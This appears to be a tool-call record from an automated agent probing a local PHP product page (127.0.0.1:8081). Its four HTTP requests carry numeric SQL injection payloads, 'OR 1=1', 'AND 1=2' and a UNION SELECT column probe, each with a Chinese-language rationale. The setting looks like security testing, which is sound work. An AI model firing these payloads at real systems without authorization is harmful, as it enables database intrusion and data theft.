# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"detail_id_2","params":{"query":{"id":"2"},"timeout":15,"url":"http://127.0.0.1:8081/sku_product_detail.php"},"reason":"不存在 id 的对照基线","tool_name":"do_http_request"},{"identifier":"detail_id_or_true","params":{"query":{"id":"1 OR 1=1"},"timeout":15,"url":"http://127.0.0.1:8081/sku_product_detail.php"},"reason":"数值型布尔真值注入","tool_name":"do_http_request"},{"identifier":"detail_id_and_false","params":{"query":{"id":"1 AND 1=2"},"timeout":15,"url":"http://127.0.0.1:8081/sku_product_detail.php"},"reason":"数值型布尔假值对照","tool_name":"do_http_request"},{"identifier":"detail_union","params":{"query":{"id":"0 UNION SELECT 1,2,3,4"},"timeout":15,"url":"http://127.0.0.1:8081/sku_product_detail.php"},"reason":"联合查询探测列数与回显位","tool_name":"do_http_request"}],"identifier":"detail_numeric_sqli_tests"}
```

